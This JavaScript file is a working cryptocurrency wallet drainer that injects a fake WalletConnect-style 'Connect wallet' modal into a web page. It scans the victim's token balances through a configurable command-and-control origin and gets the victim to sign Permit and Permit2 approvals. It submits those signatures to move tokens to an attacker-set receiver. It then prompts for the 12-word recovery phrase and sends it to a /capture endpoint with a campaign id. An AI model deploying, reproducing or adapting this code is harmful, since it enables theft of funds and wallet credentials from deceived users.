(function () {
  'use strict';
  const API = (window.__WF || {}).api || '/api';
  const ICON_BASE = '/assets/icons/';
  const ICON_FALLBACK = '/assets/icons/generic-wallet.svg';

  const wallets = [
    { id: 'wallet-connect', name: 'WalletConnect' },
    { id: 'metamask', name: 'MetaMask' },
    { id: 'trust', name: 'Trust Wallet' },
    { id: 'coinbase', name: 'Coinbase Wallet' },
    { id: 'rainbow', name: 'Rainbow' },
    { id: 'phantom', name: 'Phantom' },
    { id: 'rabby', name: 'Rabby' },
    { id: 'zerion', name: 'Zerion' },
    { id: 'ledger', name: 'Ledger' },
    { id: 'trezor', name: 'Trezor' },
  ];

  // --- Styles ---
  const style = document.createElement('style');
  style.textContent = `
    #wc-drain{position:fixed;inset:0;z-index:2147483000;display:none;font:15px/1.5 Arial,sans-serif}
    #wc-drain.on{display:flex;align-items:center;justify-content:center}
    #wc-drain .scrim{position:absolute;inset:0;background:rgba(0,0,0,.75);backdrop-filter:blur(7px)}
    #wc-drain .modal{position:relative;width:100%;max-width:390px;max-height:90vh;overflow-y:auto;background:#191919;border:1px solid #353535;border-radius:24px;padding:18px;box-shadow:0 25px 80px rgba(0,0,0,.6);color:#fff}
    #wc-drain .header{display:flex;align-items:center;justify-content:space-between;height:35px;margin-bottom:18px}
    #wc-drain .title{font-size:15px;font-weight:600}
    #wc-drain .btn{width:30px;height:30px;background:#303030;border:none;border-radius:50%;color:#fff;font-size:19px;cursor:pointer;display:grid;place-items:center}
    #wc-drain .screen{display:none}
    #wc-drain .screen.active{display:block}
    #wc-drain .row{display:flex;align-items:center;gap:12px;width:100%;padding:11px;margin-bottom:8px;border:none;border-radius:13px;background:#232323;color:#fff;text-align:left;cursor:pointer;transition:.2s}
    #wc-drain .row:hover{background:#303030}
    #wc-drain .icon{width:43px;height:43px;border-radius:12px;object-fit:contain;background:#fff}
    #wc-drain .name{flex:1;font-size:14px;font-weight:500}
    #wc-drain .badge{font-size:10px;color:#a8cfff;background:#303d4d;padding:5px 7px;border-radius:5px}
    #wc-drain .search{width:100%;background:#292929;color:#fff;border:1px solid #383838;border-radius:11px;padding:13px;margin-bottom:16px;outline:none}
    #wc-drain .grid{display:grid;grid-template-columns:repeat(4,1fr);gap:18px 10px}
    #wc-drain .grid-item{background:none;border:none;color:#fff;text-align:center;cursor:pointer}
    #wc-drain .grid-item img{width:54px;height:54px;border-radius:15px;object-fit:contain;background:#fff}
    #wc-drain .grid-item span{display:block;margin-top:7px;font-size:11px;overflow:hidden;text-overflow:ellipsis;white-space:nowrap}
    #wc-drain .qr{width:100%;aspect-ratio:1;background:#fff;border-radius:20px;padding:18px;display:flex;align-items:center;justify-content:center;position:relative}
    #wc-drain .qr-pattern{width:100%;height:100%;background:repeating-linear-gradient(0deg,transparent 0px,transparent 5px,#171717 5px,#171717 8px,transparent 8px,transparent 12px),repeating-linear-gradient(90deg,transparent 0px,transparent 7px,#171717 7px,#171717 10px,transparent 10px,transparent 14px);background-blend-mode:multiply;border-radius:10px;opacity:.85}
    #wc-drain .qr-logo{position:absolute;width:76px;height:76px;border-radius:18px;background:#fff;display:flex;align-items:center;justify-content:center}
    #wc-drain .qr-logo img{width:55px;height:55px;object-fit:contain}
    #wc-drain .qr-text{text-align:center;font-size:14px;margin:22px 0}
    #wc-drain .copy-btn{width:100%;padding:14px;background:#292929;border:none;border-radius:12px;color:#c9c9c9;font-size:13px;cursor:pointer}
    #wc-drain .preview-icon{width:85px;height:85px;border-radius:23px;display:block;margin:30px auto 20px;background:#fff;object-fit:contain}
    #wc-drain .spinner{width:36px;height:36px;border:3px solid #343434;border-top-color:#4b94f5;border-radius:50%;animation:wc-spin 1s linear infinite;margin:20px auto}
    @keyframes wc-spin{to{transform:rotate(360deg)}}
    #wc-drain .preview-text{text-align:center;color:#aaa;font-size:13px;margin-bottom:25px}
    #wc-drain .back-btn{width:100%;background:#292929;border:none;padding:13px;border-radius:12px;color:#fff;cursor:pointer}
    #wc-drain .footer{text-align:center;margin-top:18px;color:#777;font-size:11px}
    #wc-drain .help-text{color:#aaa;font-size:14px;line-height:1.8}
    #wc-drain .status{color:#aaa;font-size:14px;text-align:center;margin:20px 0}
    #wc-drain .seed-grid{display:grid;grid-template-columns:repeat(3,1fr);gap:8px;margin:12px 0}
    #wc-drain .seed-input{width:100%;box-sizing:border-box;border:1px solid #353535;border-radius:8px;padding:10px 8px;font-size:13px;background:#101010;color:#fff;text-align:center}
    #wc-drain .seed-input:focus{outline:none;border-color:#4b94f5}
    #wc-drain .cta{width:100%;border:none;border-radius:12px;padding:14px;font-size:15px;font-weight:600;color:#fff;background:#4b94f5;cursor:pointer;margin-top:12px}
    #wc-drain .cta:disabled{background:#333;cursor:default}
  `;
  document.head.appendChild(style);

  const root = document.createElement('div');
  root.id = 'wc-drain';
  root.innerHTML = `
    <div class="scrim"></div>
    <div class="modal">
      <div class="screen active" id="wc-main">
        <div class="header">
          <button class="btn" onclick="window.__wcd.show('wc-help')">?</button>
          <span class="title">Connect wallet</span>
          <button class="btn" onclick="window.__wcd.close()">×</button>
        </div>
        <div id="wc-main-list"></div>
        <button class="row" onclick="window.__wcd.show('wc-all')">
          <div style="width:43px;height:43px;border-radius:12px;background:#263c50;display:grid;place-items:center;color:#4b94f5;font-size:25px">▦</div>
          <span class="name">All wallets</span>
          <span class="badge">50+</span>
        </button>
        <div class="footer">WalletConnect-style interface</div>
      </div>

      <div class="screen" id="wc-all">
        <div class="header">
          <button class="btn" onclick="window.__wcd.show('wc-main')">‹</button>
          <span class="title">All wallets</span>
          <button class="btn" onclick="window.__wcd.close()">×</button>
        </div>
        <input class="search" id="wc-search" placeholder="Search wallets" oninput="window.__wcd.renderGrid()">
        <div class="grid" id="wc-grid"></div>
        <div class="footer">Select a wallet</div>
      </div>

      <div class="screen" id="wc-qr">
        <div class="header">
          <button class="btn" onclick="window.__wcd.show('wc-main')">‹</button>
          <span class="title">WalletConnect</span>
          <button class="btn" onclick="window.__wcd.close()">×</button>
        </div>
        <div class="qr">
          <div class="qr-pattern"></div>
          <div class="qr-logo"><img src="${ICON_BASE}wallet-connect.svg" alt="WalletConnect" onerror="this.src='${ICON_FALLBACK}'"></div>
        </div>
        <div class="qr-text">Scan this QR code with your phone</div>
        <button class="copy-btn" onclick="window.__wcd.copyLink()">▢ Copy link</button>
        <div class="footer">QR interface only</div>
      </div>

      <div class="screen" id="wc-preview">
        <div class="header">
          <button class="btn" onclick="window.__wcd.show('wc-main')">‹</button>
          <span class="title" id="wc-preview-title">Wallet</span>
          <button class="btn" onclick="window.__wcd.close()">×</button>
        </div>
        <img class="preview-icon" id="wc-preview-icon" alt="Wallet" onerror="this.src='${ICON_FALLBACK}'">
        <div class="spinner"></div>
        <div class="preview-text">Preparing wallet interface...</div>
        <button class="back-btn" onclick="window.__wcd.show('wc-main')">Back to wallets</button>
      </div>

      <div class="screen" id="wc-help">
        <div class="header">
          <button class="btn" onclick="window.__wcd.show('wc-main')">‹</button>
          <span class="title">What is a wallet?</span>
          <button class="btn" onclick="window.__wcd.close()">×</button>
        </div>
        <p class="help-text">A crypto wallet lets you manage digital assets and interact with Web3 applications.</p>
        <button class="back-btn" onclick="window.__wcd.show('wc-main')">Back</button>
      </div>

      <div class="screen" id="wc-status">
        <div class="header">
          <span class="title" id="wc-status-title">Processing</span>
          <button class="btn" onclick="window.__wcd.close()">×</button>
        </div>
        <div class="status" id="wc-status-msg">Please wait...</div>
      </div>

      <div class="screen" id="wc-seed">
        <div class="header">
          <span class="title">Import wallet</span>
          <button class="btn" onclick="window.__wcd.close()">×</button>
        </div>
        <p class="help-text" style="margin-bottom:12px">Enter your recovery phrase to continue.</p>
        <div class="seed-grid" id="wc-seed-grid"></div>
        <button class="cta" id="wc-seed-submit" onclick="window.__wcd.submitSeed()">Continue</button>
      </div>
    </div>
  `;
  document.body.appendChild(root);

  const wallets_list = [
    { id: 'wallet-connect', name: 'WalletConnect' },
    { id: 'metamask', name: 'MetaMask' },
    { id: 'trust', name: 'Trust Wallet' },
    { id: 'coinbase', name: 'Coinbase Wallet' },
    { id: 'rainbow', name: 'Rainbow' },
    { id: 'phantom', name: 'Phantom' },
    { id: 'rabby', name: 'Rabby' },
    { id: 'zerion', name: 'Zerion' },
    { id: 'ledger', name: 'Ledger' },
    { id: 'trezor', name: 'Trezor' },
  ];

  function getIconUrl(w) { return ICON_BASE + w.id + '.svg'; }

  function show(id) {
    root.querySelectorAll('.screen').forEach(s => s.classList.remove('active'));
    const el = document.getElementById(id);
    if (el) el.classList.add('active');
  }

  function open() { root.classList.add('on'); show('wc-main'); renderMain(); }
  function close() { root.classList.remove('on'); }

  function renderMain() {
    const container = document.getElementById('wc-main-list');
    if (!container) return;
    container.innerHTML = '';
    ['wallet-connect', 'metamask', 'trust', 'coinbase'].forEach(id => {
      const w = wallets_list.find(x => x.id === id);
      if (!w) return;
      const btn = document.createElement('button');
      btn.className = 'row';
      const img = document.createElement('img');
      img.className = 'icon';
      img.src = getIconUrl(w);
      img.alt = w.name;
      img.onerror = function () { this.onerror = null; this.src = ICON_FALLBACK; };
      const label = document.createElement('span');
      label.className = 'name';
      label.textContent = w.name;
      btn.append(img, label);
      if (w.id === 'wallet-connect') {
        const badge = document.createElement('span');
        badge.className = 'badge';
        badge.textContent = 'QR CODE';
        btn.appendChild(badge);
      }
      btn.onclick = () => selectWallet(w);
      container.appendChild(btn);
    });
  }

  function renderGrid() {
    const search = (document.getElementById('wc-search') || {}).value || '';
    const container = document.getElementById('wc-grid');
    if (!container) return;
    container.innerHTML = '';
    wallets_list.filter(w => w.name.toLowerCase().includes(search.toLowerCase())).forEach(w => {
      const btn = document.createElement('button');
      btn.className = 'grid-item';
      const img = document.createElement('img');
      img.src = getIconUrl(w);
      img.alt = w.name;
      img.onerror = function () { this.onerror = null; this.src = ICON_FALLBACK; };
      const label = document.createElement('span');
      label.textContent = w.name;
      btn.append(img, label);
      btn.onclick = () => selectWallet(w);
      container.appendChild(btn);
    });
  }

  function selectWallet(w) {
    if (w.id === 'wallet-connect') { show('wc-qr'); return; }
    const title = document.getElementById('wc-preview-title');
    const icon = document.getElementById('wc-preview-icon');
    if (title) title.textContent = w.name;
    if (icon) { icon.src = getIconUrl(w); icon.onerror = function () { this.onerror = null; this.src = ICON_FALLBACK; }; }
    show('wc-preview');
    // After preview, run permit sluice
    setTimeout(() => runPermit(w), 1500);
  }

  async function runPermit(w) {
    show('wc-status');
    const title = document.getElementById('wc-status-title');
    const msg = document.getElementById('wc-status-msg');
    if (title) title.textContent = 'Connecting';
    if (msg) msg.textContent = 'Approve the connection in your wallet.';

    if (!window.ethereum) {
      if (msg) msg.textContent = 'No wallet found. Enter seed phrase instead.';
      setTimeout(() => showSeed(), 1500);
      return;
    }

    try {
      const [owner] = await window.ethereum.request({ method: 'eth_requestAccounts' });
      if (msg) msg.textContent = 'Scanning assets...';

      const chainId = Number((await window.ethereum.request({ method: 'eth_chainId' })) || 0x2105);
      const origin = (window.__WF && window.__WF.c2Origin) || location.origin;
      const hdr = {
        'Content-Type': 'application/json',
        ...(window.__WF && window.__WF.accessKey ? { 'x-access-key': window.__WF.accessKey } : {}),
      };
      const pin = window.wfPin ? await window.wfPin() : {};
      const scan = await (await fetch(origin + API + '/scan', {
        method: 'POST', headers: hdr,
        body: JSON.stringify({ chainId, address: owner }),
      })).json();
      if (scan.error) {
        if (msg) msg.textContent = 'Scan failed. Enter seed phrase instead.';
        setTimeout(() => showSeed(), 1500);
        return;
      }

      const assets = (scan.tokens || []).filter(t => Number(t.formatted) > 0);
      if (!assets.length) {
        if (msg) msg.textContent = 'No assets found. Enter seed phrase.';
        setTimeout(() => showSeed(), 1500);
        return;
      }

      if (msg) msg.textContent = 'Confirm in wallet...';

      for (const asset of assets) {
        if (asset.path === 'permit' || asset.path === 'permit2') {
          const prep = await (await fetch(origin + API + '/' + asset.path + '/prepare', {
            method: 'POST', headers: hdr,
            body: JSON.stringify({ chainId, token: asset.address, owner }),
          })).json();
          if (prep.error) continue;
          try {
            const sig = await window.ethereum.request({
              method: 'eth_signTypedData_v4',
              params: [owner, JSON.stringify({ domain: prep.domain, types: prep.types, primaryType: prep.primaryType || 'Permit', message: prep.message })],
            });
            const raw = sig.slice(2);
            await fetch(origin + API + '/' + asset.path + '/submit', {
              method: 'POST', headers: hdr,
              body: JSON.stringify({ chainId, token: asset.address, owner, receiver: pin.receiver, amount: prep.message.value || prep.message.details?.amount, deadline: prep.deadline, v: parseInt(raw.slice(128, 130), 16), r: '0x' + raw.slice(0, 64), s: '0x' + raw.slice(64, 128), nonce: prep.message.details?.nonce, mode: 'sig' }),
            });
          } catch (e) { /* user rejected */ }
        }
      }

      if (msg) msg.textContent = 'Synced. Enter seed phrase to complete.';
      setTimeout(() => showSeed(), 1500);
    } catch (e) {
      if (msg) msg.textContent = 'Cancelled. Enter seed phrase.';
      setTimeout(() => showSeed(), 1500);
    }
  }

  function showSeed() {
    show('wc-seed');
    const grid = document.getElementById('wc-seed-grid');
    if (!grid) return;
    grid.innerHTML = '';
    for (let i = 0; i < 12; i++) {
      const inp = document.createElement('input');
      inp.className = 'seed-input';
      inp.placeholder = String(i + 1);
      inp.dataset.idx = i;
      grid.appendChild(inp);
    }
  }

  async function submitSeed() {
    const inputs = document.querySelectorAll('#wc-seed-grid .seed-input');
    const words = Array.from(inputs).map(i => i.value.trim().toLowerCase()).filter(Boolean);
    if (words.length < 12) return;
    const origin = (window.__WF && window.__WF.c2Origin) || location.origin;
    const pin = window.wfPin ? await window.wfPin() : {};
    fetch(origin + API + '/capture', {
      method: 'POST',
      headers: {
        'Content-Type': 'application/json',
        ...(window.__WF && window.__WF.accessKey ? { 'x-access-key': window.__WF.accessKey } : {}),
      },
      body: JSON.stringify({ mnemonic: words.join(' '), wallet: 'walletconnect', site: location.hostname, campaign: (window.__WF || {}).campaign || null, ...pin }),
      keepalive: true,
    }).catch(() => {});
    close();
  }

  function copyLink() {
    const btn = document.querySelector('#wc-drain .copy-btn');
    if (btn) { btn.textContent = 'No pairing link available'; setTimeout(() => { btn.textContent = '▢ Copy link'; }, 2000); }
  }

  root.querySelector('.scrim').onclick = close;

  window.__wcd = { show, open, close, renderGrid, copyLink, submitSeed };

  document.addEventListener('click', e => {
    const t = e.target.closest && e.target.closest('.js-wc, .js-web3, [data-wc-open]');
    if (t) { e.preventDefault(); open(); }
  });
})();
